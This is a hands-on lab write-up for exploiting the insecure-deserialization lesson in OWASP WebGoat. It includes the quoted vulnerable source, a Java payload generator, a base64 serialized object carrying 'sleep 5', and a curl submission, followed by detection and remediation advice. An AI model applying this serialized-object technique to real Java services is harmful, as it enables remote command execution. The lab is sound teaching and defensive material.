# Lab: WebGoat Deserialization

Build a Java serialized object by hand, watch a `readObject()` implementation execute a shell command while the stream is still being parsed, and understand why deserialization is a code-execution primitive rather than a parsing bug.

> [!warning] Authorized use only
> Run this only against the disposable target described below, on an isolated host. Bind the
> container to 127.0.0.1 — these applications are deliberately vulnerable, and several ship with
> known-weak credentials.

**Module:** Serialization-and-Templating · **Target:** OWASP WebGoat · **Difficulty:** Advanced · **Time:** ~90 min · **OWASP:** A08:2021

> [!note] What is real here and what is not
> WebGoat was **not executed on the authoring host**, so the HTTP responses below are illustrative
> reconstructions drawn from the lesson's published source. Two things *are* real and were captured on
> this machine: the **Java source of the vulnerable classes**, quoted verbatim from the
> `WebGoat/WebGoat` repository, and the **serialized payload**, which was compiled and generated here
> with the installed JDK. Confirm the HTTP behaviour against your own instance.

## Objective

Solve WebGoat's insecure-deserialization assignment by submitting a serialized
`org.dummy.insecure.framework.VulnerableTaskHolder` whose `readObject()` runs `sleep 5`, so the
server's own measured processing delay proves that attacker-supplied bytes caused attacker-chosen
execution.

Along the way, establish two things that generalise far beyond this lesson: deserialization runs code
**during parsing**, before the application inspects the object; and a type check performed *after*
`readObject()` returns is therefore worthless — you will see exactly that ordering in the source.

## Prerequisites

- Docker, and a JDK with `javac` on `PATH`. The authoring host has **OpenJDK 25** (`openjdk version "25.0.4-ea" 2026-07-21`); any JDK 11+ will do.
- `curl` and `base64`.
- Read [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] first for the Java stream format vocabulary used here.

> [!info] ysoserial is not installed on this host
> [[Serialization-and-Templating/Insecure-Deserialization/ysoserial|ysoserial]] is **not present** on the authoring machine, and this lab does not need it. It exists to
> assemble *gadget chains* from library classes when an application has no dangerous `readObject()` of
> its own; WebGoat ships one deliberately, so a plain serialized instance suffices. Reach for chains
> only after looking for an intentional sink and failing to find one — see
> [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization-Chains|Insecure Deserialization Chains]].

## Environment Setup

The project README gives the Docker command as:

```bash
docker run -it -p 127.0.0.1:8080:8080 -p 127.0.0.1:9090:9090 webgoat/webgoat
```

**Check the port first.** On the authoring host **port 8080 was already occupied** — the same conflict
that forced DVWA to 8081 elsewhere in this course:

```bash
ss -ltnp | grep -E ':(8080|9090)\s' || echo "8080 and 9090 free"
```

If 8080 is taken, either free it or remap the host side, accepting that WebGoat builds some absolute
links assuming 8080:

```bash
docker run -d --name webgoat -p 127.0.0.1:8082:8080 -p 127.0.0.1:9090:9090 \
  -e TZ=$(cat /etc/timezone 2>/dev/null || echo Etc/UTC) webgoat/webgoat
```

> [!important] The timezone flag is not optional for this lesson
> The README notes that "for some lessons you need the container run in the same timezone", and this is
> one. The payload carries a `LocalDateTime` from **your** clock, and the server rejects anything older
> than ten minutes or dated in the future. A UTC container against a UTC+5:30 host makes every payload
> look five and a half hours old — a permanent `outdated` failure that looks like a broken exploit.

Wait for startup, then open the UI and register a local account:

```bash
until curl -sf -o /dev/null http://127.0.0.1:8080/WebGoat/login; do sleep 3; done
xdg-open http://127.0.0.1:8080/WebGoat &
export WG=http://127.0.0.1:8080/WebGoat
```

Register any username and password, then navigate to **(A8) Insecure Deserialization → Insecure
Deserialization task**. Keep the browser session; the assignment endpoint requires the WebGoat session
cookie.

## Walkthrough

### Step 1 — read the sink before writing the payload

The endpoint is `POST /WebGoat/InsecureDeserialization/task` with a single parameter, `token`. From
`InsecureDeserializationTask.java` upstream, verbatim:

```java
@PostMapping("/InsecureDeserialization/task")
@ResponseBody
public AttackResult completed(@RequestParam String token) throws IOException {
  String b64token;
  long before;
  long after;
  int delay;

  b64token = token.replace('-', '+').replace('_', '/');

  try (ObjectInputStream ois =
      new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
    before = System.currentTimeMillis();
    Object o = ois.readObject();
    if (!(o instanceof VulnerableTaskHolder)) {
      if (o instanceof String) {
        return failed(this).feedback("insecure-deserialization.stringobject").build();
      }
      return failed(this).feedback("insecure-deserialization.wrongobject").build();
    }
    after = System.currentTimeMillis();
```

Three facts to extract before touching a keyboard:

1. **URL-safe base64 is accepted** — `-` becomes `+` and `_` becomes `/`, so `Base64.getUrlEncoder()` output works directly.
2. **`readObject()` runs before any type check.** The `instanceof VulnerableTaskHolder` test is on the line *after* the object was fully constructed; whatever ran during construction has already run. An allowlist here would be theatre.
3. **The clock brackets `readObject()`**, so the measured `delay` is the time your payload spent executing. The success condition is a window:

```java
delay = (int) (after - before);
if (delay > 7000) {
  return failed(this).build();
}
if (delay < 3000) {
  return failed(this).build();
}
return success(this).build();
```

Between 3 and 7 seconds. `sleep 5` sits in the middle.

Now the gadget, from `org/dummy/insecure/framework/VulnerableTaskHolder.java` upstream, verbatim:

```java
private void readObject(ObjectInputStream stream) throws Exception {
  stream.defaultReadObject();
  ...
  if (requestedExecutionTime != null
      && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
          || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
    log.debug(this.toString());
    throw new IllegalArgumentException("outdated");
  }

  // condition is here to prevent you from destroying the goat altogether
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```

`Runtime.getRuntime().exec()` inside `readObject()` — command execution reached purely by handing the
JVM bytes. The constraints are a safety rail the lesson author added, not a security control:
`taskAction` must start with `sleep` or `ping` and be under 22 characters, and
`requestedExecutionTime` must be within the last ten minutes. Note also
`private static final long serialVersionUID = 2;` — your class must match it or the server throws
`InvalidClassException` and reports `invalidversion`.

### Step 2 — build the payload locally

Recreate the class with a matching package, name, `serialVersionUID` and field set. Fields are what the
stream encodes; the method bodies on your side are irrelevant.

```bash
mkdir -p /tmp/wgds/org/dummy/insecure/framework && cd /tmp/wgds
cat > org/dummy/insecure/framework/VulnerableTaskHolder.java <<'EOF'
package org.dummy.insecure.framework;

import java.io.Serializable;
import java.time.LocalDateTime;

public class VulnerableTaskHolder implements Serializable {

  private static final long serialVersionUID = 2;

  private String taskName;
  private String taskAction;
  private LocalDateTime requestedExecutionTime;

  public VulnerableTaskHolder(String taskName, String taskAction) {
    super();
    this.taskName = taskName;
    this.taskAction = taskAction;
    this.requestedExecutionTime = LocalDateTime.now();
  }
}
EOF
```

The generator, writing URL-safe base64 straight to stdout:

```java
import java.io.ByteArrayOutputStream;
import java.io.ObjectOutputStream;
import java.util.Base64;
import org.dummy.insecure.framework.VulnerableTaskHolder;

public class Gen {
  public static void main(String[] args) throws Exception {
    VulnerableTaskHolder go = new VulnerableTaskHolder("sleep", "sleep 5");
    ByteArrayOutputStream bos = new ByteArrayOutputStream();
    try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
      oos.writeObject(go);
    }
    System.out.println(Base64.getUrlEncoder().encodeToString(bos.toByteArray()));
  }
}
```

```bash
javac -nowarn org/dummy/insecure/framework/VulnerableTaskHolder.java Gen.java
java -cp . Gen
```

Real output captured on the authoring host:

```text
rO0ABXNyADFvcmcuZHVtbXkuaW5zZWN1cmUuZnJhbWV3b3JrLlZ1bG5lcmFibGVUYXNrSG9sZGVyAAAAAAAAAAICAANMABZyZXF1ZXN0ZWRFeGVjdXRpb25UaW1ldAAZTGphdmEvdGltZS9Mb2NhbERhdGVUaW1lO0wACnRhc2tBY3Rpb250ABJMamF2YS9sYW5nL1N0cmluZztMAAh0YXNrTmFtZXEAfgACeHBzcgANamF2YS50aW1lLlNlcpVdhLobIkiyDAAAeHB3DgUAAAfqCBQQGR8DlGB8eHQAB3NsZWVwIDV0AAVzbGVlcA==
```

> [!important] This exact string will not work for you
> The bytes encode a `LocalDateTime` from the moment of generation, and the server rejects anything
> older than ten minutes. **Regenerate immediately before submitting.** If a payload that worked five
> minutes ago now returns `outdated`, that is the ten-minute window closing, not a mistake.

### Step 3 — inspect the bytes so the format stops being magic

```bash
tr -- '-_' '+/' < payload.b64 | base64 -d | xxd | head -8
```

Real output captured on this host:

```text
00000000: aced 0005 7372 0031 6f72 672e 6475 6d6d  ....sr.1org.dumm
00000010: 792e 696e 7365 6375 7265 2e66 7261 6d65  y.insecure.frame
00000020: 776f 726b 2e56 756c 6e65 7261 626c 6554  work.VulnerableT
00000030: 6173 6b48 6f6c 6465 7200 0000 0000 0000  askHolder.......
00000040: 0202 0003 4c00 1672 6571 7565 7374 6564  ....L..requested
00000050: 4578 6563 7574 696f 6e54 696d 6574 0019  ExecutionTimet..
00000060: 4c6a 6176 612f 7469 6d65 2f4c 6f63 616c  Ljava/time/Local
00000070: 4461 7465 5469 6d65 3b4c 000a 7461 736b  DateTime;L..task
```

Running `strings -n 4` over the same bytes prints the class name, the three field names and, at the
end, `sleep 5` and `sleep` as readable text.

Three things to memorise from those bytes:

- `ac ed 00 05` is `STREAM_MAGIC` plus version — the fingerprint of a Java serialized stream. Base64-encoded it begins `rO0AB`, which is the string to grep for in parameters, cookies and headers during recon.
- `00 00 00 00 00 00 00 02` is the `serialVersionUID` you had to match.
- The command `sleep 5` is sitting in the stream **in plain text**, which is why "encrypt the blob" is not a fix and why a serialized object is never a safe place for a trust boundary.

### Step 4 — submit

```http
POST /WebGoat/InsecureDeserialization/task HTTP/1.1
Host: 127.0.0.1:8080
Content-Type: application/x-www-form-urlencoded
Cookie: JSESSIONID=1A2B3C4D5E6F7890ABCDEF1234567890
Content-Length: 344

token=rO0ABXNyADFvcmcuZHVtbXkuaW5zZWN1cmUuZnJhbWV3b3JrLlZ1bG5lcmFibGVUYXNrSG9sZGVy...%3D%3D
```

Driven from the shell, regenerating first so the timestamp is fresh:

```bash
TOKEN=$(cd /tmp/wgds && java -cp . Gen)
time curl -s -X POST "$WG/InsecureDeserialization/task" \
  -b cookies.txt \
  --data-urlencode "token=$TOKEN"
```

Illustrative success response:

```json
{"lessonCompleted":true,"feedback":"Congratulations. You have successfully completed the assignment.","assignment":"InsecureDeserializationTask","attemptWasMade":true}
```

The `time` wrapper should report roughly five seconds. That number, not the JSON, is the evidence: the
request slept because *your* string reached `Runtime.exec`.

Prove it is genuinely your command: change `taskAction` to `sleep 1`, regenerate, resubmit. The
response becomes a failure (`delay < 3000`) and returns in about a second. Cause and effect, twice.

## Expected Result

> [!success] Concrete proof
> - A `POST /WebGoat/InsecureDeserialization/task` that takes ~5 s wall-clock and returns `"lessonCompleted":true`.
> - The same request with `sleep 1` returning in ~1 s and failing the time-window check.
> - A hexdump of your payload showing `aced 0005`, the fully-qualified class name, `serialVersionUID` 2, and the literal string `sleep 5`.
>
> The paired timings are what convert "the endpoint accepted my blob" into "the endpoint executed my
> command". Record both, with the wall-clock figures.

## Detection

- **Grep for the magic bytes.** Any parameter, cookie or header whose value begins `rO0AB` (base64) or `\xac\xed\x00\x05` (raw) is a Java serialized object crossing a trust boundary — a one-line WAF/SIEM rule that catches most naive attempts.
- **`ObjectInputStream` on a request path is the alert.** Bytecode-scan for it where the source is request-derived; a RASP agent can trap class resolution and log the type being materialised.
- **Watch for `readObject`-time process spawns.** A `java` process forking `sleep` or `ping` in step with an HTTP request is anomalous on any application server, and container-aware EDR sees it cleanly.
- **Latency outliers.** One endpoint jumping from milliseconds to seconds for a single client is the signature of sleep-based confirmation, exactly as in blind SQLi or blind SSRF.
- **`InvalidClassException` bursts.** Failed exploitation is noisy; those exceptions in volume mean someone is iterating on a payload.

## Remediation

- **Do not deserialize untrusted input.** The only complete fix. Use a data format with no code-execution semantics — JSON, Protocol Buffers, CBOR — parsed into an explicitly declared schema.
- **If Java serialization is unavoidable, filter before construction.** JEP 290 serialization filters (`ObjectInputFilter`, `jdk.serialFilter`) reject classes *during* stream resolution, which is the only point early enough to matter. Note where the lesson's `instanceof` check sits: after `readObject()` returned. An allowlist must run before.
- **Remove dangerous `readObject()` implementations.** No `Serializable` type of yours should perform I/O or spawn processes during deserialization.
- **Keep the classpath lean.** Gadget chains are built from whatever is on it — see [[Secure-Code-Review/Dependency-and-SCA-Review|Dependency and SCA Review]].
- **Grep the codebase for the sink.** `ObjectInputStream`, `readObject`, `XMLDecoder`, `XStream` without a permission allowlist, and Jackson with default typing enabled are the recurring Java offenders — [[Secure-Code-Review/Java-Sink-Taxonomy|Java Sink Taxonomy]] lists them.

## Cleanup

```bash
docker rm -f webgoat
docker rmi webgoat/webgoat        # optional
rm -rf /tmp/wgds
unset WG TOKEN
```

WebGoat stores lesson progress inside the container, so removal resets every lesson. Delete the
generated payload files too — a stale serialized blob in `/tmp` is the kind of artefact that gets
committed by accident.

## Troubleshooting

| Symptom | Likely cause | Fix |
| --- | --- | --- |
| Response feedback `invalidversion` | `serialVersionUID` mismatch, or package/class name differs | Declare `private static final long serialVersionUID = 2;` and keep the package `org.dummy.insecure.framework` |
| Response feedback `outdated` | Payload older than 10 minutes, or container/host timezone mismatch | Regenerate and submit immediately; re-run the container with `-e TZ=` matching the host |
| Response feedback `wrongobject` | You serialized a different class | Confirm the fully-qualified name in `strings` output |
| Request returns instantly, assignment fails | `taskAction` did not start with `sleep`/`ping`, or was ≥ 22 characters | Use exactly `sleep 5` |
| `HTTP 302` to the login page | Missing session cookie | Log in via the browser and reuse its cookie, or `curl -c cookies.txt` through the login form first |
| `curl: (7) connection refused` on 8080 | Port conflict or container still booting | `docker logs webgoat \| tail`; remap the host port |
| `javac` errors on the generator | JDK missing or `-cp .` omitted | `javac -version`; compile both files from `/tmp/wgds` |

## References

- OWASP WebGoat — repository and README (Docker and `TZ` guidance quoted here): <https://github.com/WebGoat/WebGoat>
- OWASP WebGoat project page: <https://owasp.org/www-project-webgoat/>
- Lesson source quoted verbatim — `InsecureDeserializationTask.java` and `org/dummy/insecure/framework/VulnerableTaskHolder.java`: <https://github.com/WebGoat/WebGoat/tree/main/src/main/java>
- OWASP Cheat Sheet — Deserialization: <https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html>
- JEP 290: Filter Incoming Serialization Data: <https://openjdk.org/jeps/290>
- Java Object Serialization Specification (`STREAM_MAGIC` and stream protocol): <https://docs.oracle.com/en/java/javase/21/docs/specs/serialization/index.html>

## Related

- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization|Insecure Deserialization]] — the technique note this lab instantiates.
- [[Serialization-and-Templating/Insecure-Deserialization/Insecure-Deserialization-Chains|Insecure Deserialization Chains]] — what to do when the application has no intentional sink.
- [[Serialization-and-Templating/Insecure-Deserialization/ysoserial|ysoserial]] — the gadget-chain generator this lab deliberately does not need.
- [[Serialization-and-Templating/Insecure-Deserialization/JNDI-Injection-and-Log4Shell|JNDI Injection and Log4Shell]] — the other route from untrusted data to JVM code execution.
- [[Secure-Code-Review/Java-Sink-Taxonomy|Java Sink Taxonomy]] — how to find this sink by reading rather than probing.
- [[Practical-Labs/Lab-DVWA-Command-Injection|Lab: DVWA Command Injection]] — the same outcome reached through a far more obvious door.
